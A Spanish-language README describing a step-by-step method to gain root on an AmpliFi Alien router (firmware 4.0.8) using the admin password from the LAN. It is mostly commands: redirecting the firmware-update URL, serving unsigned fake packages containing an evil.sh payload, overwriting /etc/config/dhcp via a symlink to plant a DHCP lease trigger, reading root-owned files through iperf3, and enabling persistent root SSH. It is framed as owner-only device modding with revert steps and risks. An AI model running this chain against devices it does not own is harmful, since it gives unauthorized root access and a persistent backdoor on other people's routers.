# Root en AmpliFi Alien (`AFi-ALN-R`, stock 4.0.8) sin UART

Método local que parte de la contraseña de administrador y llega a una shell
root en el router. Probado una vez en un `AFi-ALN-R` con stock `4.0.8` el
16-dic-2026. No usa UART, recovery ni reinicio, y no escribe en la NAND.

**Solo para equipos propios.** Requiere estar en la LAN y la contraseña de
administrador. No es un ataque remoto sin credenciales. No está probado en
`4.0.6` ni en otros modelos o versiones. Ubiquiti puede corregirlo en una
actualización.

## Resumen de la cadena

1. El servicio admin del puerto 9016 (TLS, SRP, `caps=1` SecretStream) permite
   a un admin autenticado cambiar `fwupdate.url` con
   `FwUpdate.SetFwUpdateConfig`.
2. `fwupdated` (root) descarga y ejecuta un paquete `filterdns` sin firma RSA.
3. **Run A:** un paquete `filterdns` falso pasa el SHA-256 del actualizador y
   extrae `tools/evil.sh` como root en `/tmp/dns-filter-db/tools/evil.sh`.
4. **Run B:** un segundo paquete incluye el symlink
   `package.plain -> /etc/config/dhcp`. Al descifrar sobre ese symlink, el
   actualizador sobrescribe `/etc/config/dhcp` con una copia que añade
   `option leasetrigger '/tmp/dns-filter-db/tools/evil.sh'` en
   `config odhcpd 'odhcpd'`.
5. Se recarga `odhcpd` y un `DHCPREQUEST` dispara el `leasetrigger` como root.
6. El payload escribe `SSH` en `prst` (`misc`), arranca `dropbear` en el puerto
   22 y permite entrar por SSH como `ubnt` (uid 0) con la contraseña de admin.

## Requisitos

- Router `AFi-ALN-R` stock `4.0.8`, PC en la LAN y contraseña de admin.
- Python 3, `openssl`, cliente `iperf3` y `paramiko`
  (`python3 -m pip install paramiko`).
- Variables de entorno (ningún script lleva IP ni contraseña fijas):

```bash
export ROUTER_IP=<IP_ROUTER>
export PC_IP=<IP_PC>
export SRP9016_PASSWORD='<CONTRASENA_ADMIN>'
export ROUTER_PASSWORD="$SRP9016_PASSWORD"
export ADMIN_PASSWORD="$SRP9016_PASSWORD"
```

## Pasos

### 0. Guardar el `/etc/config/dhcp` original

Antes de ser root se pueden leer archivos con `Device.RunIperf` (iperf3 corre
como root). `reverse_read.sh` lo usa para traer el archivo:

```bash
./scripts/reverse_read.sh "$ROUTER_IP" /etc/config/dhcp ./dhcp.orig
```

Guarda `dhcp.orig`: es la copia para revertir. No lo publiques (tiene los
equipos, IPs y MAC de tu LAN).

### 1. Comprobar la sesión del puerto 9016

```bash
python3 scripts/alien_rpc.py --call FwUpdate GetFwUpdateConfig '{}'
```

Por defecto: `url=https://www.ubnt.com/update/amplifi/check/` y
`channel=stable`.

### 2. Construir los dos paquetes

```bash
python3 scripts/make_pkgs.py --dhcp-base ./dhcp.orig \
  --version-a 9.9.9 --version-b 9.9.10
```

Genera `build/pkgA.bin` (Run A) y `build/pkgB.bin` (Run B). Las versiones deben
ser distintas a la versión local de `dns-filter-db` (`dfv`, en el equipo
probado era `1.0.7`) y distintas entre sí. Si no salta la descarga, mira el
log del servidor HTTP para ver el `dfv=` real y cambia las versiones.

### 3. Servir los paquetes desde el PC

```bash
cp build/pkgA.bin www/pkgA.bin
python3 scripts/render_www.py --version 9.9.9 --pkg-name pkgA.bin
python3 -m http.server 18080 --bind 0.0.0.0 --directory www
```

`render_www.py` crea `www/check/index.html` con `PC_IP` y el puerto. Comprueba
desde el PC que `http://<IP_PC>:18080/check/` devuelve el JSON y
`http://<IP_PC>:18080/pkgA.bin` devuelve el paquete.

### 4. Apuntar `fwupdate` al PC y ejecutar Run A

El objeto va **sin envolver**:

```bash
TS=$(python3 -c "import time;print(int(time.time()*1000000))")
python3 scripts/alien_rpc.py \
  --call FwUpdate SetFwUpdateConfig \
    "{\"distributed_config\":{\"LastUpdateTimestamp\":\"$TS\"},\"fw_update_config\":{\"url\":\"http://<IP_PC>:18080/check/\",\"channel\":\"beta\"}}" \
  --call FwUpdate GetFwUpdateConfig '{}'
python3 scripts/alien_rpc.py --timeout 45 --call FwUpdate CheckForFwUpdate '{}'
```

Espera unos segundos y verifica sin SSH:

```bash
./scripts/reverse_read.sh "$ROUTER_IP" /tmp/dns-filter-db/tools/evil.sh ./evilA.sh
sha256sum ./evilA.sh scripts/payload.sh
```

Los dos hashes deben coincidir.

### 5. Run B: sobrescribir `/etc/config/dhcp`

```bash
cp build/pkgB.bin www/pkgB.bin
python3 scripts/render_www.py --version 9.9.10 --pkg-name pkgB.bin
python3 scripts/alien_rpc.py --timeout 45 --call FwUpdate CheckForFwUpdate '{}'
```

Espera unos segundos y verifica:

```bash
./scripts/reverse_read.sh "$ROUTER_IP" /etc/config/dhcp ./dhcp_afterb.txt
grep -n leasetrigger ./dhcp_afterb.txt
```

Debe aparecer `option leasetrigger '/tmp/dns-filter-db/tools/evil.sh'`. Es
normal que el actualizador termine con error **después** de escribir el
archivo, porque el symlink desaparece antes de extraer `package.plain`.

### 6. Recargar `odhcpd` y disparar el trigger

```bash
python3 scripts/web_client.py --host "$ROUTER_IP" restart-dhcp
python3 scripts/trigger_dhcp.py --router-ip "$ROUTER_IP" --pc-ip "$PC_IP"
```

Un `DHCPDISCOVER` aislado no disparó el trigger en la prueba; el
`DHCPREQUEST` sí. A los ~2 s el puerto 22 debe estar abierto. Verifica los
marcadores sin SSH:

```bash
./scripts/reverse_read.sh "$ROUTER_IP" /tmp/root-ran ./root-ran.txt
./scripts/reverse_read.sh "$ROUTER_IP" /tmp/root-done ./root-done.txt
cat ./root-ran.txt ./root-done.txt
```

Debe mostrar `uid=0` y `misc=SSH`.

### 7. Entrar por SSH

```bash
python3 scripts/ssh_exec.py --host "$ROUTER_IP" 'id; uname -a; /usr/bin/prst_tool -r misc'
```

Usuario `ubnt`, contraseña de administrador; `ubnt` es uid 0. La cuenta `root`
sigue bloqueada en `/etc/shadow`.

## Revertir

1. **Resetear `fwupdate` por 9016** a los valores de fábrica:

```bash
TS=$(python3 -c "import time;print(int(time.time()*1000000))")
python3 scripts/alien_rpc.py \
  --call FwUpdate SetFwUpdateConfig \
    "{\"distributed_config\":{\"LastUpdateTimestamp\":\"$TS\"},\"fw_update_config\":{\"url\":\"https://www.ubnt.com/update/amplifi/check/\",\"channel\":\"stable\"}}"
```

2. **Restaurar `/etc/config/dhcp`:** está en RAM (`/tmp/persist`), así que un
   reinicio también lo limpia. Sin reiniciar, copia `dhcp.orig` sobre
   `/tmp/persist/etc/config/dhcp` y recarga `odhcpd` con
   `python3 scripts/web_client.py --host "$ROUTER_IP" restart-dhcp` o
   `/etc/init.d/odhcpd restart`.

3. **Borrar temporales:** `rm -rf /tmp/dns-filter-db /tmp/dns-filter-db.* /tmp/dns-filter-db.package /tmp/root-ran /tmp/root-done`.

4. **Quitar SSH persistente:** `/etc/init.d/dropbear stop` y
   `/usr/bin/prst_tool -e misc`. Ojo: quitar `SSH` de `prst/misc` también
   desactiva el SSH del recovery de fábrica. Tras reiniciar, confirma que el
   puerto 22 está cerrado.

## Riesgos

- **SSH root persistente:** el flag `SSH` queda en la partición MTD `prst` y
  sobrevive a reinicios. Mientras esté activo, `dropbear` escucha en el puerto
  22 y cualquier equipo de la LAN que sepa la contraseña de admin entra como
  uid 0.
- **Garantía/soporte:** enviar el router a soporte con estos cambios o con SSH
  activo puede anular la garantía o complicar el diagnóstico.
- **Configuración:** `fwupdate` queda con URL/canal de prueba en `cfg` hasta
  resetearlo; Run B sustituye `/etc/config/dhcp` y una configuración mala puede
  dejar la LAN sin DHCP hasta restaurar `dhcp.orig` o reiniciar.
- **Actualizaciones:** Ubiquiti puede corregir esta cadena en una versión
  posterior.
- **Sin garantía:** uso solo en equipos propios y bajo tu propio riesgo.
  Licencia MIT; ver `LICENSE`.
